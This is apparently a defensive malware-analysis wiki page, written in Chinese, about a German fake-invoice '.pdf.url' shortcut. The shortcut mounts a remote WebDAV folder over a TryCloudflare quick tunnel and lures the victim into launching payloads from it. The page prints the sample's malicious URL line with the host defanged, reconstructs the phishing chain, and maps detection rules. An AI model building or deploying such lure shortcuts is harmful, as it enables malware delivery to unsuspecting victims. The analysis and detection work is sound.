---
title: "Windows 2026-04 德语假发票 TryCloudflare WebDAV 快捷方式 Rechnung_2026_04.pdf.url（寄生 Cloudflare 临时隧道挂载远程目录实样）"
type: sample-analysis
track: "高危权限诱导"
platform: "Windows"
family: "TryCloudflare-WebDAV-URL"
sha256: "04b2be899ff46dbd58bcd7f843eb3024fc334039940470591384d7d7ce84e475"
first_seen: "2026-04-28"
source_pool: "live_malwarebazaar"
sample_on_disk: true
local_sample_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\04b2be899ff46dbd\04b2be899ff46dbd58bcd7f843eb3024fc334039940470591384d7d7ce84e475.url"
local_archive_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\04b2be899ff46dbd58bcd7f843eb3024fc334039940470591384d7d7ce84e475.zip"
parent_page: "[事件] AsyncRAT滥用TryCloudflare临时隧道与假税务发票远控窃密.md"
attack_surface: ["Windows-URL-WebDAV-Mount", "Cloudflare-QuickTunnel-Abuse"]
coercion_mechanisms: ["german-monthly-invoice-pdf-double-ext-lure"]
evasion_techniques: ["trycloudflare-ephemeral-tunnel-webdav", "file-scheme-remote-folder-auto-mount"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
analyzed_at: "2026-12-07"
---

# Windows 2026-04 德语假发票 TryCloudflare WebDAV 快捷方式 Rechnung_2026_04.pdf.url（寄生 Cloudflare 临时隧道挂载远程目录实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `04b2be899ff46dbd58bcd7f843eb3024fc334039940470591384d7d7ce84e475` |
| **归档 SHA-256（MalwareBazaar）** | `04b2be899ff46dbd58bcd7f843eb3024fc334039940470591384d7d7ce84e475` |
| **原始文件名 / 类型** | `Rechnung_2026_04_46220671079901.pdf.url` / `url`（`170` B） |
| **所属赛道 / 平台 / 家族** | `高危权限诱导` / `Windows` / `TryCloudflare-WebDAV-URL` |
| **首次捕获日期 / 情报标签** | `2026-04-28` / `HUN, url` |
| **本地解包实样路径** | [04b2be899ff46dbd58bcd7f843eb3024fc334039940470591384d7d7ce84e475.url](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/04b2be899ff46dbd/04b2be899ff46dbd58bcd7f843eb3024fc334039940470591384d7d7ce84e475.url) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\04b2be899ff46dbd\04b2be899ff46dbd58bcd7f843eb3024fc334039940470591384d7d7ce84e475.url`) |
| **本地原始加密归档路径** | [04b2be899ff46dbd58bcd7f843eb3024fc334039940470591384d7d7ce84e475.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/04b2be899ff46dbd58bcd7f843eb3024fc334039940470591384d7d7ce84e475.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\04b2be899ff46dbd58bcd7f843eb3024fc334039940470591384d7d7ce84e475.zip`) |
| **挂载父页面** | [[[事件] AsyncRAT滥用TryCloudflare临时隧道与假税务发票远控窃密]] |

## 2. 实样深度逆向摘要

2026-04-28 实时捕获的 170 字节德语发票双扩展名 `.url` 实样 **`Rechnung_2026_04_46220671079901.pdf.url`**。样本利用 Windows 资源管理器对 `file://` 域名路径自动回退至 WebClient（WebDAV over HTTPS）的特性，将目标直指免费且瞬时销毁的 **Cloudflare Quick Tunnel 白域 `URL=file://toolbar-anime-environmental-episodes[.]trycloudflare[.]com/Dokumente`**，诱导受害者打开远程攻击者托管的“发票文件夹”并双击其中伪装成文档的恶意 LNK/MSI/EXE！

## 3. 二进制 / 静态结构硬证据

- **载体格式与大小**：`url` / `170` 字节
- Cloudflare 临时隧道 + WebDAV 极简挂载：`URL=file://toolbar-anime-environmental-episodes[.]trycloudflare[.]com/Dokumente`，完全零本地恶意脚本代码、完全借白域 `trycloudflare.com` 绕过邮件网关。

## 4. 真实诱导与攻击链还原

德语财务发票邮件附带 `.pdf.url` -> 网关未发现任何 PE/脚本代码而放行 -> 受害者双击后资源管理器经 `trycloudflare[.]com` 挂载远程 WebDAV 文件夹 `/Dokumente` -> 诱骗运行远程恶意载荷。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + 3B-Agent`
- **分层拦截落点与评审支撑**：`SG` 对 `.url` 文件内出现 `URL=file://*.trycloudflare.com` 等公有临时隧道 WebDAV 挂载指令零误报判黑；`HSDR` 阻断通过 WebDAV 远程共享路径启动脚本或可执行程序。
